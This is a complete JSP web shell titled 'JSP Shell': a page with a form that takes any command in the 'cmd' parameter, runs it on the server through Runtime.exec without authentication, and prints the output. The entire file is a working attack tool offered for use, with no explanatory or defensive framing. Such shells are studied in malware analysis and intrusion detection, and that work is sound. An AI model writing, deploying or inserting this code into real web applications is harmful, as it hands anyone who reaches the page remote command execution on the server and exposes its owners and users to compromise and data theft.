<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if(cmd != null) {
    out.println("<pre>");
    Process p = Runtime.getRuntime().exec(cmd);
    InputStream is = p.getInputStream();
    BufferedReader br = new BufferedReader(new InputStreamReader(is));
    String line;
    while((line = br.readLine()) != null) {
        out.println(line);
    }
    br.close();
    out.println("</pre>");
}
%>
<html>
<head><title>JSP Shell</title></head>
<body>
<h1>JSP Shell</h1>
<form method="get">
<input type="text" name="cmd" size="50">
<input type="submit" value="Execute">
</form>
</body>
</html>